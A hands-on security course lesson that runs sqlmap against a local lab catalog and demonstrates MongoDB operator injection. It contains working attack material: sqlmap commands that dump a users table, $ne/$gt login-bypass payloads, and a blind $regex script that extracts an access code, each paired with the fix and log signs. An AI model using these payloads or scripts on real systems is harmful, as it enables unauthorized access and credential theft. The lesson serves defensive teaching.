# Lesson 21.13: sqlmap and NoSQL injection

Module 21: Web and API security · about 90 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

MITRE ATT&CK's page for Exploit Public-Facing Application (T1190) lists sqlmap among the tools real intruders have used to automate SQL injection. It's the same free program a tester points at their own application before release. The tool doesn't know which of the two is running it, and it says so: every run starts with a notice that using it against targets "without prior mutual consent is illegal".

Injection also didn't stop at SQL. On May 27, 2021, NVD published CVE-2021-22911 in the Rocket.Chat chat server: improper input sanitization "could lead to unauthenticated NoSQL injection, resulting potentially in RCE", scored 9.8. No SQL statement was involved. [SQL injection in depth](21-12_sql-injection-in-depth.md) (Lesson 21.12) had you find and exploit every flaw by hand. This lesson runs the standard tool against the same catalog, to see what it finds, what it misses and how loud it is, and then moves to a database that has no SQL at all and is injectable anyway.

## Before you start

- Recall parameter binding and input validation from [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5), the catalog, its routes and `blind.py` from [SQL injection in depth](21-12_sql-injection-in-depth.md) (Lesson 21.12), and the firewall from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9).
- The lab folder `~/m21lab/sqli` from that lesson, with `catalog_app.py`, `lab.sh` and `catlog.py`. If `ls ~/m21lab/sqli/catalog_app.py` reports `No such file or directory`, run that lesson's first block again.
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3, curl and the venv `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1). The course's run used Python 3.12.3 and curl 8.5.0 on Ubuntu 24.04 under WSL2 on December 3, 2026.
- Two pinned Python packages in that venv. The sqlmap package is the SQL injection testing tool; its PyPI project names the tool's two authors. The mongomock package is a library that answers MongoDB queries in memory, written for testing code that uses MongoDB's Python driver, so this lesson needs no database server. The next block installs both. It needs internet and no sudo, changes only `~/m21-venv`, and makes the venv first if you skipped [The browser security model](21-01_browser-security.md) (Lesson 21.1).

**Linux**

```bash
# Make the Module 21 venv if it doesn't exist yet (an existing venv is kept as it is)
python3 -m venv ~/m21-venv
# Install the two packages at the versions the course ran (-q prints only problems)
~/m21-venv/bin/pip install -q sqlmap==1.10.12 mongomock==4.3.0
# Print the versions now in the venv
~/m21-venv/bin/sqlmap --version; ~/m21-venv/bin/python -c "import mongomock; print('mongomock', mongomock.__version__)"
```

```text
1.10.12#pip
mongomock 4.3.0
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

Run sqlmap only against this lab on `127.0.0.1`. Pointing it at a system you don't own or have written permission to test is an attack, and the tool's own notice says so. The accounts and codes are made up and labeled `FAKE`. Each service listens on `127.0.0.1` only and stops at the end of its block.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Run sqlmap against an application you own, read its findings, and retest a fix with it.
- Explain why a clean scan isn't proof, and recognize a sqlmap run in an application log and a firewall log.
- Bypass a sign-in with MongoDB query operators, read a secret with `$regex`, and fix both with type checks.
- Say what a web application firewall does to a scanner and what it does to operator injection.

## Automated testing with sqlmap

### The problem

Joe Doe (`jdoe`) has fixed the catalog and wants proof for the release review. Rerunning yesterday's requests by hand shows that those requests fail, and no more. Maya Patel (`mpatel`) asks for a tool run against both builds: the same tests, the same way, every release. You also want to know what such a run looks like from the catalog's side, because the next one may not be yours.

### What the tool does

**sqlmap** is an open source command-line tool that finds SQL injection in a web request and then uses it: it identifies the database, lists its tables and copies out their rows. It automates the steps of the previous lesson. Given a URL, it changes one parameter at a time and watches the answers, working through the techniques you ran by hand. Its `--technique` option names them by letter: `B` boolean-based blind, `E` error-based, `U` UNION query, `S` stacked queries, `T` time-based blind and `Q` inline queries.

Two more options decide how hard it looks. `--level` (1 to 5, default 1) adds payloads and places to inject, such as cookies from level 2. `--risk` (1 to 3, default 1) adds heavier tests: sqlmap's documentation says risk 2 adds heavy time-based queries and risk 3 adds `OR`-based tests, which could change every row if the injected statement were an `UPDATE`. The defaults are deliberately gentle, and that has a cost you'll see.

The sqlmap tool keeps a session file per target, so later runs reuse what earlier ones found; `--flush-session` starts over. `--batch` answers its questions with the defaults. A tester runs it only inside an agreed scope, a subject [Rules of engagement and safety](../22_Authorized_security_testing/22-01_rules-of-engagement.md) (Lesson 22.1) covers in full.

### Worked example: a scan, a dump and a clean result

The block keeps the shared options in a variable: no questions, no proxy, and results under `sqlmap-out` in the lab folder. It tests the found catalog's `owner` parameter with three techniques, dumps the `users` table through whatever it found, and runs the same test against the fixed catalog. The full sqlmap output goes to a file each time, and `grep` shows the lines that matter. Last, it counts the found catalog's log lines by client program.

**Linux**

```bash
# Work in the lab folder, load the helpers and start fresh catalog logs
cd ~/m21lab/sqli && . ./lab.sh && rm -f found-catalog.log fixed-catalog.log
# Keep the sqlmap command and the options every run shares in SQLMAP: no questions, no proxy, results under sqlmap-out
SQLMAP="$HOME/m21-venv/bin/sqlmap --batch --ignore-proxy --output-dir=$PWD/sqlmap-out"
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Test the found catalog's owner parameter with the boolean, error and UNION techniques, saving the output in scan1.txt
$SQLMAP --flush-session --technique=BEU -u 'http://127.0.0.1:21021/api/datasets?owner=jlee' > scan1.txt 2>&1
# Show the legal notice, the conclusion, the techniques confirmed and the database identified
grep -E "legal disclaimer|identified the following|Type:|Title:|back-end DBMS:" scan1.txt | cut -c1-150
# Dump the users table through the injection found, saving the output in scan2.txt
$SQLMAP -u 'http://127.0.0.1:21021/api/datasets?owner=jlee' -T users --dump > scan2.txt 2>&1
# Show the dumped table
grep -A7 '^Table: users' scan2.txt
# Run the first test against the fixed catalog, saving the output in scan3.txt
$SQLMAP --flush-session --technique=BEU -u 'http://127.0.0.1:21022/api/datasets?owner=jlee' > scan3.txt 2>&1
# Show its conclusion
grep CRITICAL scan3.txt | cut -c1-150
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Count the found catalog's log lines by client program
grep -o '"agent": "[^"]*"' found-catalog.log | sort | uniq -c
```

```text
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all a
sqlmap identified the following injection point(s) with a total of 45 HTTP(s) requests:
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Type: error-based
    Title: SQLite >= 3.9 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON path)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
back-end DBMS: SQLite
Table: users
[2 entries]
+----+--------+---------+---------------------+
| id | name   | role    | api_token           |
+----+--------+---------+---------------------+
| 1  | jlee   | analyst | FAKE-tok-jlee-19c2  |
| 2  | admin  | admin   | FAKE-tok-admin-7d41 |
+----+--------+---------+---------------------+
[20:58:01] [CRITICAL] all tested parameters do not appear to be injectable. Try to increase values for '--level'/'--risk' options if you wish to perfo
     54 "agent": "sqlmap/1.10.12#pip (https://sqlmap.org)"
```

In a few seconds sqlmap confirmed three techniques on `owner`, each the automated form of something you did by hand. Its error-based test is titled `JSON path`: the same `json_extract` trick, which it carries as a ready-made payload. It named the database as SQLite and printed the whole `users` table. Against the fixed catalog the same test ended with `all tested parameters do not appear to be injectable`. That pair of results, flawed build found and fixed build clean, is the retest Maya asked for.

The last line is the catalog's view: a few dozen requests in seconds, every one announcing itself with a `User-Agent` that starts with `sqlmap/`. A default run is not quiet. An attacker can change that header with one option, as the firewall example shows, so treat the name as a gift when it appears and never as the test for whether you were scanned.

### A clean scan isn't proof

The sqlmap tool reports what its chosen tests found. With the default level and risk it doesn't send every test it has, and for a route that leaks nothing but time it needs the tests it holds back.

### Worked example: the route the default scan missed

The block points sqlmap at the two blind routes. On `/api/exists` it uses the boolean technique to dump one column. On `/api/track` it first runs with defaults, then with the time-based technique, the database named, level 3 and risk 2. That last run makes SQLite build a 250 MB random value several times: it takes around 20 seconds and needs about 1 GB of free memory.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh found log
cd ~/m21lab/sqli && . ./lab.sh && rm -f found-catalog.log
# Keep the sqlmap command and the options every run shares in SQLMAP: no questions, no proxy, results under sqlmap-out
SQLMAP="$HOME/m21-venv/bin/sqlmap --batch --ignore-proxy --output-dir=$PWD/sqlmap-out"
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Wait until it answers
wait_port 21021
# Dump the api_token column through the true-or-false route with the boolean technique, saving the output in scan4.txt
$SQLMAP --flush-session --technique=B -u 'http://127.0.0.1:21021/api/exists?name=soil-2026' -T users -C api_token --dump > scan4.txt 2>&1
# Show the technique confirmed and the values retrieved
grep -E "Type:|retrieved:" scan4.txt | cut -c1-150
# Test the track route with sqlmap's defaults, saving the output in scan5.txt
$SQLMAP --flush-session -u 'http://127.0.0.1:21021/api/track?ref=soil-2026' > scan5.txt 2>&1
# Show its conclusion
grep CRITICAL scan5.txt | cut -c1-110
# Test the track route again: time-based only, told the database is SQLite, at level 3 and risk 2
$SQLMAP --flush-session --technique=T --dbms=SQLite --level=3 --risk=2 -u 'http://127.0.0.1:21021/api/track?ref=soil-2026' > scan6.txt 2>&1
# Show its conclusion and the technique confirmed
grep -E "CRITICAL|identified the following|Type:|Title:" scan6.txt | cut -c1-150
# Stop the catalog and wait for it to exit
kill $FOUND; wait 2>/dev/null
# Count the log lines for the exists route, then the track requests that took over a second
python3 catlog.py found-catalog.log /api/exists | wc -l; python3 catlog.py found-catalog.log /api/track | awk '$1 > 1000' | wc -l
```

```text
    Type: boolean-based blind
[20:58:02] [INFO] retrieved: 2
[20:58:02] [INFO] retrieved: FAKE-tok-jlee-19c2
[20:58:02] [INFO] retrieved: FAKE-tok-admin-7d41
[20:58:04] [CRITICAL] all tested parameters do not appear to be injectable. Try to increase values for '--leve
sqlmap identified the following injection point(s) with a total of 52 HTTP(s) requests:
    Type: time-based blind
    Title: SQLite > 2.0 AND time-based blind (heavy query)
326
10
```

The boolean run read both tokens through `true` and `false`, as `blind.py` did, with a few hundred requests. The default run on the track route then reported that nothing was injectable. You know that's wrong: you timed that route yourself in the previous lesson. The tuned run found it, with a test titled `time-based blind (heavy query)`, sqlmap's substitute for a sleep function on SQLite.

So the tool's "not injectable" means "not with these tests." It's good evidence when the same options found the flaw in the old build, which is why the retest above ran both. It's weak evidence on a route nobody has tested any other way. The slow requests in the catalog's log are that tuned run seen from the server.

### Check your understanding

1. The first sqlmap run confirmed three techniques. What did it do that you did by hand in the previous lesson, and what does it add?
2. The default scan of `/api/track` said the parameter doesn't seem injectable. Why was that wrong, and what changed in the run that found it?
3. Name two signs of a sqlmap run in the catalog's own log, and say which one an attacker can remove easily.

## Operator injection in a document database

### The problem

Northstar's field stations sign in to a small service with a user name and an access code. It doesn't use SQL. Accounts are documents in a MongoDB-style collection, and the sign-in looks one up with a query built as a Python dictionary, with no string pasting anywhere. Joe says injection is impossible by design: "there's no query text to inject into."

### A query made of data

A document database stores records as documents, much like JSON objects, and a query is a document too. `{"user": "jlee", "code": "abc"}` asks for accounts whose `user` is `jlee` and whose `code` is `abc`. MongoDB's own FAQ makes Joe's point: a client "builds a BSON object, not a string", so "traditional SQL injection attacks are not a problem."

The catch is that a value in a query may itself be a document. A **Query operator** is a key starting with `$` inside a query that asks for a comparison other than equality: `$ne` matches values that are not equal to the one given, `$gt` values that are greater, `$regex` values that match a pattern. `{"code": {"$ne": ""}}` asks for accounts whose code is anything except the empty string.

**NoSQL injection** is injection into a query for a database that doesn't use SQL, where input changes the logic of the query instead of staying a value in it. CWE-943 is the general weakness, and SQL injection (CWE-89) is one of its children. Its most common form here is **Operator injection**: the application expects a plain value such as a string, the client sends an object holding a query operator, and the application passes it into the query unchanged. JSON makes that easy, because a JSON body can put an object wherever a string was expected. OWASP's NoSQL Security Cheat Sheet states it in one line: "Building a query object does not prevent operator injection when an untrusted value is itself an object."

![Operator injection: the application expects the code as a string, the client sends an object holding the operator $ne, and because the application passes the value into the query unchanged, the query asks for jlee's account with any code except the empty string.](assets/21-13-operator-injection.svg)

### Worked example: signing in without the code

The block writes `access_app.py`. It keeps two accounts in a mongomock collection and signs a client in when `find_one({'user': user, 'code': code})` finds an account, with `user` and `code` taken from the JSON body. The `found` mode passes them straight in. The `fixed` mode first requires both to be strings. It also holds no readable code: it finds the account by user name only and compares a salted slow hash, as [Hashes, signatures and key exchange](../09_Cryptography_and_PKI/09-03_signatures.md) (Lesson 9.3) teaches. `set_code.py` writes those hashes to `codes.json`. Every request is logged to `MODE-access.log`. A small `login` function posts a JSON body and prints the answer.

**Linux**

```bash
# Work in the lab folder, load the helpers and start fresh sign-in logs
cd ~/m21lab/sqli && . ./lab.sh && rm -f found-access.log fixed-access.log
# Write set_code.py: give one account a new access code and keep only its salted hash, in codes.json
cat > set_code.py <<'PY'
"""Set one account's access code for access_app.py's fixed mode (teaching tool).
Usage: python3 set_code.py USER ROLE [CODE]     Without CODE it makes a random one and prints it once."""
import hashlib, json, os, secrets, sys


def slow_hash(code, salt):
    return hashlib.scrypt(code.encode(), salt=salt, n=2**17, r=8, p=1, maxmem=256 * 1024 * 1024, dklen=32)


if __name__ == '__main__':
    user, role = sys.argv[1:3]
    code = sys.argv[3] if len(sys.argv) > 3 else 'FAKE-' + secrets.token_urlsafe(16)
    codes = json.load(open('codes.json')) if os.path.exists('codes.json') else {}
    salt = secrets.token_bytes(16)
    codes[user] = {'role': role, 'salt': salt.hex(), 'hash': slow_hash(code, salt).hex()}
    with open('codes.json', 'w') as f:
        os.chmod('codes.json', 0o600)
        json.dump(codes, f, indent=1)
    if len(sys.argv) == 3:
        print(code)
PY
# Write access_app.py: the made-up field-station sign-in, as found or fixed
cat > access_app.py <<'PY'
"""Made-up Northstar field-station sign-in for Lesson 21.13 (teaching only; listens on 127.0.0.1).
Usage: python3 access_app.py found|fixed PORT
POST /api/login  JSON {"user": U, "code": C}  signs in when an account has that user name and access code.
The accounts live in a mongomock collection, which answers MongoDB queries in memory with no server.
found keeps the codes as plain text and logs them; fixed reads salted hashes from codes.json (see set_code.py)."""
import hmac, json, sys
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import mongomock
from set_code import slow_hash

MODE, PORT = sys.argv[1], int(sys.argv[2])
LOG = open(MODE + '-access.log', 'a', buffering=1)
accounts = mongomock.MongoClient().northstar.accounts
if MODE == 'found':
    accounts.insert_many([
        {'user': 'jlee', 'role': 'analyst', 'code': 'FAKE-code-jlee-3b7'},
        {'user': 'admin', 'role': 'admin', 'code': 'FAKE-code-admin-e52'},
    ])
else:
    accounts.insert_many([dict(record, user=user) for user, record in json.load(open('codes.json')).items()])
NOBODY = {'salt': '00' * 16, 'hash': '00' * 32}             # compared for an unknown user, so the time is the same


def matches(account, code):
    """True if the account exists and the code's slow hash equals the stored one."""
    record = account or NOBODY
    same = hmac.compare_digest(slow_hash(code, bytes.fromhex(record['salt'])), bytes.fromhex(record['hash']))
    return same and account is not None


def for_log(body):
    """What the fixed mode logs: the user, and the code's type with any operator names, never the code."""
    if not isinstance(body, dict):
        return {'type': type(body).__name__}
    shown = {}
    for field in ('user', 'code'):
        value = body.get(field)
        operators = sorted(value) if isinstance(value, dict) else None
        shown[field] = value if field == 'user' and isinstance(value, str) else {'type': type(value).__name__, 'keys': operators}
    return shown


class Access(BaseHTTPRequestHandler):
    server_version, sys_version = 'northstar', ''

    def log_message(self, *args):
        pass

    def reply(self, status, body):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)
        LOG.write(json.dumps({'mode': MODE, 'body': self.body if MODE == 'found' else for_log(self.body),
                              'status': status, 'answer': body, 'client': self.client_address[0],
                              'time': datetime.now(timezone.utc).isoformat(timespec='seconds')}) + '\n')

    def do_POST(self):
        self.body = None
        try:
            self.body = json.loads(self.rfile.read(int(self.headers.get('Content-Length', 0))))
            user, code = self.body['user'], self.body['code']
        except Exception:
            return self.reply(400, {'error': 'send JSON with user and code'})
        if MODE == 'fixed' and not (isinstance(user, str) and isinstance(code, str)):
            return self.reply(400, {'error': 'refused: user and code must be text'})
        try:
            if MODE == 'found':
                account = accounts.find_one({'user': user, 'code': code})
            else:
                account = accounts.find_one({'user': user})
                if not matches(account, code):
                    account = None
        except Exception as e:
            return self.reply(500, {'error': '%s: %s' % (type(e).__name__, e)})
        if account:
            return self.reply(200, {'signed_in': account['user'], 'role': account['role']})
        return self.reply(401, {'error': 'wrong user or code'})


ThreadingHTTPServer(('127.0.0.1', PORT), Access).serve_forever()
PY
# Define login PORT JSON: post the JSON to the sign-in and print the answer with its status
login() { call -H 'Content-Type: application/json' -d "$2" -w ' [%{http_code}]\n' http://127.0.0.1:$1/api/login; }
# Start codes.json again with the two made-up codes, as hashes (a real code never goes on a command line)
rm -f codes.json; python3 set_code.py jlee analyst FAKE-code-jlee-3b7; python3 set_code.py admin admin FAKE-code-admin-e52
# Start the found sign-in on 21031 in the background
~/m21-venv/bin/python access_app.py found 21031 & FOUND=$!
# Start the fixed sign-in on 21032 in the background
~/m21-venv/bin/python access_app.py fixed 21032 & FIXED=$!
# Wait until both answer
wait_port 21031; wait_port 21032
# Found: jlee with the right code, then admin with a guess
login 21031 '{"user": "jlee", "code": "FAKE-code-jlee-3b7"}'; login 21031 '{"user": "admin", "code": "guess"}'
# Found: admin with a code that is "not equal to the empty string"
login 21031 '{"user": "admin", "code": {"$ne": ""}}'
# Found: any user and any code "greater than the empty string"
login 21031 '{"user": {"$gt": ""}, "code": {"$gt": ""}}'
# Fixed: the right code, then the $ne object
login 21032 '{"user": "jlee", "code": "FAKE-code-jlee-3b7"}'; login 21032 '{"user": "admin", "code": {"$ne": ""}}'
# Stop both and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Show the bodies and statuses the found sign-in logged, then the last two lines of the fixed one
cut -c1-100 found-access.log; tail -n 2 fixed-access.log | cut -c1-118
```

```text
{"signed_in": "jlee", "role": "analyst"} [200]
{"error": "wrong user or code"} [401]
{"signed_in": "admin", "role": "admin"} [200]
{"signed_in": "jlee", "role": "analyst"} [200]
{"signed_in": "jlee", "role": "analyst"} [200]
{"error": "refused: user and code must be text"} [400]
{"mode": "found", "body": {"user": "jlee", "code": "FAKE-code-jlee-3b7"}, "status": 200, "answer": {
{"mode": "found", "body": {"user": "admin", "code": "guess"}, "status": 401, "answer": {"error": "wr
{"mode": "found", "body": {"user": "admin", "code": {"$ne": ""}}, "status": 200, "answer": {"signed_
{"mode": "found", "body": {"user": {"$gt": ""}, "code": {"$gt": ""}}, "status": 200, "answer": {"sig
{"mode": "fixed", "body": {"user": "jlee", "code": {"type": "str", "keys": null}}, "status": 200, "answer": {"signed_i
{"mode": "fixed", "body": {"user": "admin", "code": {"type": "dict", "keys": ["$ne"]}}, "status": 400, "answer": {"err
```

A wrong guess was refused, as it should be. Then `{"$ne": ""}` in place of the code signed in as admin: the query asked for an account named admin whose code is not empty, and there is one. With `$gt` in both fields nobody needed to be named at all, and the service signed in as the first account it found. No quote, no comment marker, no SQL. The query's logic changed because a value arrived as an object.

The fixed mode answered the same body with `refused: user and code must be text`. That check is the fix: decide the type each field must have, and refuse anything else before the query is built. The cheat sheet's advice is the same, "Validate the expected scalar type before constructing the filter".

The fixed mode has a second layer. It stores a salted slow hash of each code, so a question such as "does the code start with F?" has nothing readable to ask about, and a stolen copy of the collection doesn't hand over the codes. It looks the account up by user name and compares hashes, and it does the same slow work for a name that doesn't exist, so the answer time doesn't tell which names do. The hash doesn't replace the type check: an object in the `user` field would still choose an account.

The log shows what to look for. A sign-in body normally holds two strings. An object in a field that should be a string, with a key starting with `$`, is never a typo.

Look at what else the found log holds: its first line is Jordan's (`jlee`) working code, in plain text. That's a fault of its own, because anyone who can read the log can sign in. The fixed log keeps the user, the type of the code field and any operator names, and never the code.

### Check your understanding

4. Joe's code never builds query text. Why was the sign-in injectable anyway?
5. What exactly did the query ask the database when the code was `{"$ne": ""}`?
6. Why does the fix check types, instead of removing `$` characters from the input?

## Blind NoSQL extraction and what the firewall sees

### The problem

Signing in as admin is bad enough. Jordan Lee (`jlee`) asks the next question: can an attacker also learn the admin's real access code, to use on other systems or after the bypass is fixed? The service only ever answers signed in or refused. And the firewall from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9) is in front of everything now, so Maya wants to know what it does for this service and against a scanner.

### The same one-bit channel

Signed in or refused is a true-or-false answer, and you know what that's worth. `$regex` turns it into questions about the stored value: `{"$regex": "^F"}` signs in only if the code starts with F. Extend the pattern one character at a time and the code spells itself out. It's blind SQL injection's method with a different operator.

MongoDB has one more door, which mongomock can't open. **Server-side JavaScript** is JavaScript code that the database server itself runs as part of an operation; in MongoDB the `$where` operator takes a string of JavaScript and evaluates it for each document. If input reaches a `$where` string, the attacker is writing code that runs inside the database, and MongoDB's FAQ warns that with it and three other operations "you must exercise care" to keep users from "submitting malicious JavaScript". The server can be started with scripting turned off (`--noscripting`, or `security.javascriptEnabled: false` in its configuration file), and MongoDB's documentation recommends its `$expr` operator over `$where` where possible. This lab can only show the stand-in's limit: mongomock refuses `$where` outright, as you'll see.

### Worked example: spelling out the code

The block writes `nosql_blind.py`, which asks `$regex` questions until it has the whole code, and runs it against both modes. It then asks mongomock a `$where` query directly, and last it points sqlmap at the found sign-in (`--ignore-code=401` tells it that a 401 answer is normal here).

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh found log
cd ~/m21lab/sqli && . ./lab.sh && rm -f found-access.log
# Write nosql_blind.py: read the admin's access code through $regex questions
cat > nosql_blind.py <<'PY'
"""Read the admin's access code out of the lab sign-in with $regex questions (teaching tool).
Usage: python3 nosql_blind.py PORT     It talks to 127.0.0.1 only."""
import json, re, string, sys, urllib.error, urllib.request

PORT = int(sys.argv[1])
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
ALPHABET = string.ascii_letters + string.digits + '-_'
asked = 0


def signs_in(code):
    """True if the service signs admin in with this value in the code field."""
    global asked
    asked += 1
    body = json.dumps({'user': 'admin', 'code': code}).encode()
    request = urllib.request.Request('http://127.0.0.1:%d/api/login' % PORT, body, {'Content-Type': 'application/json'})
    try:
        with OPENER.open(request, timeout=10) as answer:
            return answer.status == 200
    except urllib.error.HTTPError:
        return False


def main():
    if not signs_in({'$regex': '^'}):
        print('port %d: the $regex operator was not accepted (%d request), so nothing to read this way' % (PORT, asked))
        return
    known = ''
    while not signs_in({'$regex': '^' + re.escape(known) + '$'}):       # stop when the whole code matches
        for letter in ALPHABET:
            if signs_in({'$regex': '^' + re.escape(known + letter)}):   # does the code start with this?
                known += letter
                break
        else:
            print('port %d: stuck after %r' % (PORT, known))
            return
    print('port %d: read %d characters with %d requests: %s' % (PORT, len(known), asked, known))


main()
PY
# Start the found sign-in on 21031 in the background
~/m21-venv/bin/python access_app.py found 21031 & FOUND=$!
# Start the fixed sign-in on 21032 in the background
~/m21-venv/bin/python access_app.py fixed 21032 & FIXED=$!
# Wait until both answer
wait_port 21031; wait_port 21032
# Run the script against the found sign-in, then the fixed one
python3 nosql_blind.py 21031; python3 nosql_blind.py 21032
# Count the sign-in attempts the found service logged, and how many of them were refused
wc -l < found-access.log; grep -c '"status": 401' found-access.log
# Ask mongomock itself to run a $where query
~/m21-venv/bin/python -c "
import mongomock
try:
    mongomock.MongoClient().db.accounts.find_one({'\$where': 'this.code.length > 0'})
except NotImplementedError as e:
    print('NotImplementedError:', e)
"
# Point sqlmap at the found sign-in's JSON body, saving the output in scan7.txt
$HOME/m21-venv/bin/sqlmap --batch --ignore-proxy --output-dir=$PWD/sqlmap-out --flush-session --ignore-code=401 -u http://127.0.0.1:21031/api/login --data '{"user": "admin", "code": "guess"}' > scan7.txt 2>&1
# Show its conclusion
grep CRITICAL scan7.txt | cut -c1-110
# Stop both and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
port 21031: read 19 characters with 523 requests: FAKE-code-admin-e52
port 21032: the $regex operator was not accepted (1 request), so nothing to read this way
523
502
NotImplementedError: The $where operator is not implemented in mongomock yet
[20:58:22] [CRITICAL] all tested parameters do not appear to be injectable. Try to increase values for '--leve
```

The script recovered the 19-character code from yes and no alone. It needed several hundred sign-in attempts, nearly all of them refused, and that is the signal in the log: hundreds of failed sign-ins for one account in a few seconds, each carrying an object where the code should be. The fixed mode refused the first question, because `{"$regex": ...}` isn't a string.

The mongomock library answered the `$where` query with `NotImplementedError`, so nothing in this lab runs JavaScript. A real MongoDB server would have evaluated it.

The sqlmap run tested both JSON fields and found nothing, on a service you signed in to without a code a few minutes ago. It speaks SQL, and this flaw isn't SQL. A scanner's silence covers only the class of flaw it tests for.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, in front of both found services on port 21020: `/catalog/` goes to the catalog and `/access/` to the sign-in. `waf-test.sh` sends the sign-in attacks through it. Then sqlmap scans the catalog through the firewall twice, the second time with `--random-agent`, which replaces its `User-Agent` with a browser's.

**Linux**

```bash
# Work in the lab folder, load the helpers, and start a fresh waf folder and found log
cd ~/m21lab/sqli && . ./lab.sh && rm -rf waf found-catalog.log && mkdir -p waf/data waf/tmp
# Keep the sqlmap command and the options every run shares in SQLMAP: no questions, no proxy, results under sqlmap-out
SQLMAP="$HOME/m21-venv/bin/sqlmap --batch --ignore-proxy --output-dir=$PWD/sqlmap-out"
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21020, one path per service, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21020
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /catalog/ http://127.0.0.1:21021/
ProxyPass /access/ http://127.0.0.1:21031/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: an ordinary sign-in, then the operator attacks, to the firewall's port
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21020/access/api/login
j() { call -o /dev/null -w "%{http_code} $1\n" -H 'Content-Type: application/json' -d "$2" "$W"; }
j 'sign-in, ordinary' '{"user": "jlee", "code": "FAKE-code-jlee-3b7"}'
j 'sign-in, $ne' '{"user": "admin", "code": {"$ne": ""}}'
j 'sign-in, $gt twice' '{"user": {"$gt": ""}, "code": {"$gt": ""}}'
j 'sign-in, $regex question' '{"user": "admin", "code": {"$regex": "^FAKE-code-a"}}'
call -o /dev/null -w "%{http_code} form field named code[\$ne]\n" --data-urlencode 'user=admin' --data-urlencode 'code[$ne]=' "$W"
SH
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & CATALOG=$!
# Start the found sign-in on 21031 in the background
~/m21-venv/bin/python access_app.py found 21031 & ACCESS=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until all three answer
wait_port 21021; wait_port 21031; wait_port 21020
# Send the sign-in requests through the firewall, then summarize the audit log
bash waf-test.sh; python3 waflog.py waf/audit.log
# Empty the audit log
: > waf/audit.log
# Scan the catalog through the firewall with sqlmap's defaults, saving the output in scan8.txt
$SQLMAP --flush-session -u 'http://127.0.0.1:21020/catalog/api/datasets?owner=jlee' > scan8.txt 2>&1
# Show its conclusion and the error codes it met, then count the audit entries
grep -E "CRITICAL|Forbidden" scan8.txt | cut -c1-110; echo "audit entries: $(wc -l < waf/audit.log)"
# Empty the audit log again
: > waf/audit.log
# Scan again with a browser's User-Agent, saving the output in scan9.txt
$SQLMAP --flush-session --random-agent -u 'http://127.0.0.1:21020/catalog/api/datasets?owner=jlee' > scan9.txt 2>&1
# Show its conclusion and the error codes it met
grep -E "CRITICAL|Forbidden" scan9.txt | cut -c1-110
# Stop Apache, then both services, and wait for them to exit
